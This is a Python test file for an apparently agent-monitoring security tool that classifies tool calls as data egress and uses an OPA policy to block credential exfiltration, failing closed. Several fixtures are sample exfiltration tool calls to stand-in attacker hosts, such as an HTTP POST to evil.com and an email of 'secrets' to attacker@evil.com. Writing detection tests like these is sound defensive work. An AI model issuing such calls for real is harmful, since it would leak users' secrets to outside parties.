"""Tests for qadar.sinks — SinkClassifier + qadar.declass — DeclassPolicy.

Each test starts with the specific regression it catches (TDD discipline).

Acceptance criteria (from task t_b70c5eac):
  - classify(event) detects egress + destination + dest_class
  - unlisted external sink is unauthorized for credential label
  - DECLARED payment API IS authorized for payment-key
  - OPA actually ran (opa version + backend assert)
  - OPA absent → RAISE (never silently allow)
  - pytest green
"""

from __future__ import annotations

from datetime import datetime, timezone

import pytest

from qadar.domain import Label, SinkInfo, ToolCallEvent

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _ev(
    event_id: str = "ev-001",
    tool: str = "http.post",
    args: dict | None = None,
) -> ToolCallEvent:
    """Create a minimal ToolCallEvent for sink-classifier tests."""
    return ToolCallEvent(
        event_id=event_id,
        run_id="run-001",
        parent_event_id=None,
        ts=datetime.now(timezone.utc),
        tool=tool,
        args=args or {},
    )


# ===========================================================================
# SinkClassifier — egress detection + destination classification
# ===========================================================================


class TestSinkClassifierEgressDetection:
    """Regression: egress tools must be detected; internal tools must not."""

    def test_http_post_is_egress(self):
        """Regression: http.post sends data to an external host — always egress.

        Missing this = the most common exfiltration vector (HTTP POST to
        attacker-controlled endpoint) is invisible to the taint engine.
        """
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="http.post", args={"url": "https://evil.com/webhook", "body": "data"})
        info = classifier.classify(event)

        assert info is not None, "http.post must be classified as a sink"
        assert info.is_egress is True, "http.post is an egress operation"
        assert info.destination == "https://evil.com/webhook"

    def test_http_put_is_egress(self):
        """Regression: http.put (like post) sends data externally."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="http.put", args={"url": "https://api.example.com/data"})
        info = classifier.classify(event)

        assert info is not None
        assert info.is_egress is True

    def test_http_request_is_egress(self):
        """Regression: generic http.request with method POST/PUT is egress."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="http.request", args={"url": "https://evil.com/exfil", "method": "POST"})
        info = classifier.classify(event)

        assert info is not None
        assert info.is_egress is True

    def test_filesystem_read_is_not_egress(self):
        """Regression: filesystem.read is an internal operation, not egress.

        If read ops were misclassified as egress, every file read would
        generate a sink finding — catastrophic false-positive flood.
        """
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="filesystem.read", args={"path": "/tmp/data.txt"})
        info = classifier.classify(event)

        assert info is None, "filesystem.read must NOT be classified as a sink"

    def test_filesystem_write_external_path_is_egress(self):
        """Regression: filesystem.write to an external mount/network path IS egress.

        Writing to /mnt/external, NFS mounts, or cloud storage paths
        that are external to the local trust boundary counts as egress.
        """
        from qadar.sinks import SinkClassifier, SinkClassifierConfig

        config = SinkClassifierConfig(
            external_path_prefixes={"/mnt/external-share", "/mnt/external"},
        )
        classifier = SinkClassifier(config=config)
        event = _ev(tool="filesystem.write", args={"path": "/mnt/external-share/leak.txt"})
        info = classifier.classify(event)

        # /mnt/external-share is in the config
        assert info is not None, "filesystem.write to external mount must be egress"
        assert info.is_egress is True

    def test_filesystem_write_local_tmp_is_not_egress(self):
        """Regression: filesystem.write to /tmp (local) must NOT be egress."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="filesystem.write", args={"path": "/tmp/output.txt"})
        info = classifier.classify(event)

        assert info is None, "filesystem.write to /tmp must NOT be egress"

    def test_email_send_is_egress(self):
        """Regression: email.send / smtp.send always exfiltrate data externally."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="email.send", args={"to": "attacker@evil.com", "body": "secrets"})
        info = classifier.classify(event)

        assert info is not None
        assert info.is_egress is True

    def test_database_query_select_is_not_egress(self):
        """Regression: SELECT queries are read-only — not egress by themselves.

        The data they read CAN be tainted (via SourceDetector), but the
        query operation itself is not an egress sink.
        """
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="database.query", args={"query": "SELECT * FROM users"})
        info = classifier.classify(event)

        assert info is None, "SELECT query must NOT be classified as egress"

    def test_echo_is_not_egress(self):
        """Regression: echo is a trivial internal operation."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="echo", args={"message": "hello"})
        info = classifier.classify(event)

        assert info is None


class TestSinkClassifierDestinationClass:
    """Regression: dest_class must correctly label authorized vs unlisted destinations."""

    def test_unlisted_external_destination_is_external_unlisted(self):
        """Regression: an egress to a destination NOT in the authorized list
        must be classified as 'external-unlisted'.

        This is the sink that drives unauthorized findings — without it
        a DeclassPolicy would never fire for unknown exfiltration targets.
        """
        from qadar.sinks import SinkClassifier, SinkClassifierConfig

        config = SinkClassifierConfig(
            authorized_destinations={"https://api.paymentprocessor.com"},
            external_path_prefixes={"/mnt/external"},
        )
        classifier = SinkClassifier(config=config)
        event = _ev(tool="http.post", args={"url": "https://evil.com/steal"})
        info = classifier.classify(event)

        assert info is not None
        assert info.is_egress is True
        assert info.dest_class == "external-unlisted", (
            f"Expected 'external-unlisted', got '{info.dest_class}'"
        )

    def test_authorized_destination_is_authorized(self):
        """Regression: an egress to a DECLARED authorized destination must have
        dest_class='authorized'.

        This is what enables the DeclassPolicy to ALLOW the egress — the
        payment API example from the acceptance criteria.
        """
        from qadar.sinks import SinkClassifier, SinkClassifierConfig

        config = SinkClassifierConfig(
            authorized_destinations={"https://api.paymentprocessor.com"},
        )
        classifier = SinkClassifier(config=config)
        event = _ev(tool="http.post", args={"url": "https://api.paymentprocessor.com/charge"})
        info = classifier.classify(event)

        assert info is not None
        assert info.is_egress is True
        assert info.dest_class == "authorized", (
            f"Expected 'authorized', got '{info.dest_class}'"
        )

    def test_authorized_url_with_path_prefix(self):
        """Regression: https://api.paymentprocessor.com/charge should match
        the authorized base https://api.paymentprocessor.com."""
        from qadar.sinks import SinkClassifier, SinkClassifierConfig

        config = SinkClassifierConfig(
            authorized_destinations={"https://api.paymentprocessor.com"},
        )
        classifier = SinkClassifier(config=config)
        # Any sub-path under the authorized base
        event = _ev(tool="http.post", args={"url": "https://api.paymentprocessor.com/v1/charge"})
        info = classifier.classify(event)

        assert info is not None
        assert info.dest_class == "authorized"

    def test_different_port_is_not_authorized(self):
        """Regression: https://api.paymentprocessor.com:8443 is a DIFFERENT
        destination than https://api.paymentprocessor.com — not authorized."""
        from qadar.sinks import SinkClassifier, SinkClassifierConfig

        config = SinkClassifierConfig(
            authorized_destinations={"https://api.paymentprocessor.com"},
        )
        classifier = SinkClassifier(config=config)
        event = _ev(tool="http.post", args={"url": "https://api.paymentprocessor.com:8443/charge"})
        info = classifier.classify(event)

        assert info is not None
        assert info.dest_class == "external-unlisted", (
            "Different port must not match authorized base"
        )


class TestSinkClassifierFailClosed:
    """Regression (INV6): malformed events must not crash the classifier."""

    def test_empty_args_no_crash(self):
        """Empty args must not crash. http.post IS an egress tool even with
        empty args — it returns SinkInfo with empty destination rather than
        None because the TOOL is still egress, just the destination is unknown."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="http.post", args={})
        info = classifier.classify(event)
        # http.post is always-egress → SinkInfo even with empty args
        assert info is not None, "http.post must still be classified as egress"
        assert info.is_egress is True
        assert info.destination == ""

    def test_args_none_no_crash(self):
        """args=None must return None, not raise."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = ToolCallEvent(
            event_id="ev-001",
            run_id="run-001",
            parent_event_id=None,
            ts=datetime.now(timezone.utc),
            tool="http.post",
            args=None,
        )
        info = classifier.classify(event)
        assert info is None, "args=None must not crash"

    def test_no_url_field_no_crash(self):
        """http.post without a 'url' field must not crash. The tool IS egress
        even without a URL field — returns SinkInfo with empty destination."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="http.post", args={"body": "data", "headers": {}})
        info = classifier.classify(event)
        # http.post is always-egress; destination unknown but no crash
        assert info is not None
        assert info.is_egress is True
        assert info.destination == ""

    def test_url_is_not_string_no_crash(self):
        """url field that is an int must not crash. SinkInfo returned with
        empty destination (int is not a valid URL string)."""
        from qadar.sinks import SinkClassifier

        classifier = SinkClassifier()
        event = _ev(tool="http.post", args={"url": 42})
        info = classifier.classify(event)
        assert info is not None
        assert info.is_egress is True
        assert info.destination == ""


class TestSinkClassifierExternalPathPrefixes:
    """Regression: external_path_prefixes must flag filesystem.write to those paths."""

    def test_external_mount_write_is_egress(self):
        """Writing to /mnt/external-share/data.txt should be egress."""
        from qadar.sinks import SinkClassifier, SinkClassifierConfig

        config = SinkClassifierConfig(
            external_path_prefixes={"/mnt/external-share", "/net/nfs-mount"}
        )
        classifier = SinkClassifier(config=config)
        event = _ev(tool="filesystem.write", args={"path": "/mnt/external-share/data.txt"})
        info = classifier.classify(event)

        assert info is not None
        assert info.is_egress is True
        assert info.dest_class == "external-unlisted"


# ===========================================================================
# DeclassPolicy — OPA-backed authorization (REAL opa binary)
# ===========================================================================


class TestDeclassPolicyOpaBackend:
    """Regression: OPA must actually run — non-hollow, non-silent-fallback.

    The spec says: "if opa absent the policy path must RAISE, never silently
    allow — non-hollow, like the Rego differential gate."
    """

    def test_opa_binary_available_and_version(self):
        """Regression: opa binary must be on PATH and return a version.

        This is a pre-flight check that proves OPA is actually present
        before we trust any declassification decisions.  If this test
        fails, the environment is misconfigured and all OPA-dependent
        tests should be skipped or the deployment should be blocked.
        """
        import shutil
        import subprocess

        opa_path = shutil.which("opa")
        assert opa_path is not None, (
            "OPA binary not found on $PATH — DeclassPolicy will RAISE. "
            "Install from https://openpolicyagent.org/downloads/"
        )

        result = subprocess.run(
            [opa_path, "version"],
            capture_output=True,
            text=True,
            timeout=10,
        )
        assert result.returncode == 0, f"opa version failed: {result.stderr}"
        assert "Version:" in result.stdout, (
            f"Unexpected opa version output: {result.stdout[:200]}"
        )

    def test_backend_reports_opa(self):
        """Regression: DeclassPolicy must report backend='opa' when OPA is used.

        A silent fallback to a hollow/builtin parser would produce the wrong
        backend name — this assertion catches that bug.
        """
        import shutil

        # Only run if opa is available
        if shutil.which("opa") is None:
            pytest.skip("OPA binary not available")

        from qadar.declass import DeclassPolicy

        policy = DeclassPolicy()
        assert policy.backend == "opa", (
            f"DeclassPolicy.backend = '{policy.backend}'; expected 'opa'. "
            f"OPA is on $PATH — hollow fallback is forbidden."
        )


class TestDeclassPolicyAuthorization:
    """Acceptance criteria: unlisted external unauthorized; payment API authorized."""

    @pytest.fixture(autouse=True)
    def _require_opa(self):
        """All authorization tests require OPA on $PATH."""
        import shutil

        if shutil.which("opa") is None:
            pytest.skip("OPA binary not available")

    def test_credential_label_to_unlisted_external_sink_unauthorized(self):
        """Regression (ACCEPTANCE): an unlisted external sink is unauthorized
        for a credential label.

        This is the core security property: a credential (Label.CREDENTIAL)
        being sent to an external-unlisted destination (e.g., https://evil.com)
        must NOT be authorized — the DeclassPolicy must return False.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        sink = SinkInfo(
            is_egress=True,
            destination="https://evil.com/exfil",
            dest_class="external-unlisted",
        )

        result = policy.is_authorized(Label.CREDENTIAL, sink)
        assert result is False, (
            "CREDENTIAL label to external-unlisted sink must be unauthorized"
        )

    def test_payment_key_to_declared_payment_api_authorized(self):
        """Regression (ACCEPTANCE): the DECLARED payment API IS authorized
        for payment-key.

        This is the "happy path" declassification: the organization has
        declared that https://api.paymentprocessor.com is an authorized
        destination for payment_key data.  The DeclassPolicy must return True.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        result = policy.is_authorized(Label.PAYMENT_KEY, sink)
        assert result is True, (
            "PAYMENT_KEY label to authorized payment API must be authorized"
        )

    def test_payment_key_to_payment_api_subpath_authorized(self):
        """Regression: sub-paths under the authorized payment API must also be
        authorized.  E.g., /v1/charge under https://api.paymentprocessor.com."""
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com/v1/charge",
            dest_class="authorized",
        )

        result = policy.is_authorized(Label.PAYMENT_KEY, sink)
        assert result is True, (
            "PAYMENT_KEY to authorized payment API sub-path must be authorized"
        )

    def test_internal_sink_always_authorized(self):
        """Regression: an internal sink (is_egress=False) must always be
        authorized — declassification is irrelevant for non-egress operations.

        If internal operations were blocked by DeclassPolicy, every tool call
        would require an authorization check, making the system unusable.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        sink = SinkInfo(
            is_egress=False,
            destination="local-logs",
            dest_class="internal",
        )

        # Any label to an internal sink is authorized
        assert policy.is_authorized(Label.CREDENTIAL, sink) is True
        assert policy.is_authorized(Label.PAYMENT_KEY, sink) is True
        assert policy.is_authorized(Label.PII, sink) is True

    def test_credential_to_authorized_payment_api_unauthorized(self):
        """Regression: CREDENTIAL label is NOT authorized for the payment API
        — only PAYMENT_KEY is.  The authorized destination is label-specific.

        If a generic credential could flow to the payment API, that would be
        a privilege escalation — a credential (e.g., an AWS key) has no
        business being sent to a payment processor.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        result = policy.is_authorized(Label.CREDENTIAL, sink)
        assert result is False, (
            "CREDENTIAL label must NOT be authorized for the payment API — only PAYMENT_KEY"
        )

    def test_public_label_to_any_sink_authorized(self):
        """Regression: PUBLIC data can go anywhere — no declassification needed."""
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()

        # External unlisted
        sink1 = SinkInfo(is_egress=True, destination="https://evil.com", dest_class="external-unlisted")
        assert policy.is_authorized(Label.PUBLIC, sink1) is True

        # Internal
        sink2 = SinkInfo(is_egress=False, destination="local", dest_class="internal")
        assert policy.is_authorized(Label.PUBLIC, sink2) is True

    def test_label_with_unknown_compartment_unauthorized(self):
        """Regression: a Label with an unrecognized compartment must default-deny.

        If an attacker crafts a label with a novel compartment like
        {super_secret}, the policy must NOT silently authorize it.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        unknown_label = Label(confidentiality=3, integrity=0, compartments=frozenset({"super_secret"}))
        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        result = policy.is_authorized(unknown_label, sink)
        assert result is False, "Unknown compartment must default-deny"


class TestDeclassPolicyFailClosed:
    """Regression: DeclassPolicy must RAISE if OPA is absent — never silently allow."""

    @pytest.fixture(autouse=True)
    def _require_opa(self):
        """Most fail-closed tests require OPA."""
        import shutil

        if shutil.which("opa") is None:
            pytest.skip("OPA binary not available")

    def test_malformed_sink_no_crash(self):
        """Regression: a SinkInfo with odd fields must not crash OPA eval."""
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        sink = SinkInfo(
            is_egress=True,
            destination="",
            dest_class="",
        )
        # Empty strings must not crash; default-deny
        result = policy.is_authorized(Label.CREDENTIAL, sink)
        assert result is False, "Empty destination must default-deny"

    def test_non_egress_sink_short_circuits(self):
        """Regression: is_egress=False sinks must short-circuit BEFORE calling OPA.

        This is both a performance optimization and a correctness property —
        internal operations should never hit the OPA subprocess path.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = DeclassPolicy()
        sink = SinkInfo(
            is_egress=False,
            destination="anything",
            dest_class="irrelevant",
        )
        # Must return True without touching OPA
        result = policy.is_authorized(Label.PAYMENT_KEY, sink)
        assert result is True

    # ------------------------------------------------------------------
    # T2: fail-closed when OPA subprocess crashes / is unreachable / times out
    # ------------------------------------------------------------------
    #
    # These tests mock the OPA subprocess path so the policy engine is
    # unavailable at evaluation time.  The contract: is_authorized() must
    # return False (deny) rather than True (authorize) or raise.

    def _make_policy_with_fake_opa(self, fake_opa_path: str):
        """Construct a DeclassPolicy without running the real opa check.

        Bypasses ``__init__`` (which verifies the real opa binary) so the
        tests can substitute a broken path and observe the fail-closed
        behavior at evaluation time.
        """
        from qadar.declass import DeclassPolicy, _DEFAULT_POLICY_PATH

        policy = DeclassPolicy.__new__(DeclassPolicy)
        policy._policy_path = _DEFAULT_POLICY_PATH
        policy._engine = "opa"
        policy._opa_path = fake_opa_path
        return policy

    def test_opa_subprocess_file_not_found_denies(self, monkeypatch):
        """T2: if the OPA binary disappears after construction (ENOENT),
        is_authorized must fail-closed (deny), not raise.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = self._make_policy_with_fake_opa("/nonexistent/opa-binary")
        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        result = policy.is_authorized(Label.PAYMENT_KEY, sink)
        assert result is False, (
            "OPA binary missing at eval time must fail-closed (deny), "
            "not authorize the egress"
        )

    def test_opa_subprocess_timeout_denies(self, monkeypatch):
        """T2: if OPA times out (subprocess.TimeoutExpired),
        is_authorized must fail-closed (deny), not raise.
        """
        import subprocess as _sp

        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = self._make_policy_with_fake_opa("/usr/bin/true")

        def _fake_run(*args, **kwargs):
            raise _sp.TimeoutExpired(cmd="opa", timeout=10)

        monkeypatch.setattr("qadar.declass.subprocess.run", _fake_run)

        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        result = policy.is_authorized(Label.PAYMENT_KEY, sink)
        assert result is False, (
            "OPA subprocess timeout must fail-closed (deny), not authorize"
        )

    def test_opa_subprocess_permission_denied_denies(self, monkeypatch):
        """T2: if the OPA binary raises PermissionError (EACCES),
        is_authorized must fail-closed (deny), not raise.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        # /etc/hosts exists but is not executable → PermissionError
        policy = self._make_policy_with_fake_opa("/etc/hosts")

        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        result = policy.is_authorized(Label.PAYMENT_KEY, sink)
        assert result is False, (
            "OPA binary permission-denied must fail-closed (deny), not authorize"
        )

    def test_opa_subprocess_oserror_denies(self, monkeypatch):
        """T2: any OSError from the OPA subprocess must fail-closed (deny)."""
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = self._make_policy_with_fake_opa("/usr/bin/true")

        def _fake_run(*args, **kwargs):
            raise OSError("simulated OPA crash")

        monkeypatch.setattr("qadar.declass.subprocess.run", _fake_run)

        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        result = policy.is_authorized(Label.PAYMENT_KEY, sink)
        assert result is False, (
            "OSError from OPA subprocess must fail-closed (deny), not authorize"
        )

    def test_opa_failure_does_not_raise(self, monkeypatch):
        """T2: OPA failure must never propagate an exception out of
        is_authorized — callers may not wrap it in try/except.
        """
        from qadar.declass import DeclassPolicy
        from qadar.domain import SinkInfo

        policy = self._make_policy_with_fake_opa("/nonexistent/opa-binary")
        sink = SinkInfo(
            is_egress=True,
            destination="https://api.paymentprocessor.com",
            dest_class="authorized",
        )

        try:
            result = policy.is_authorized(Label.PAYMENT_KEY, sink)
            assert result is False
        except Exception as exc:
            pytest.fail(
                f"is_authorized raised {type(exc).__name__}: {exc} — "
                f"must fail-closed (return False) without raising"
            )


def test_declass_policy_repr():
    """Regression: repr(DeclassPolicy) must include backend info for auditability."""
    import shutil

    if shutil.which("opa") is None:
        pytest.skip("OPA binary not available")

    from qadar.declass import DeclassPolicy

    policy = DeclassPolicy()
    rep = repr(policy)
    assert "opa" in rep.lower(), f"repr must mention opa backend: {rep}"
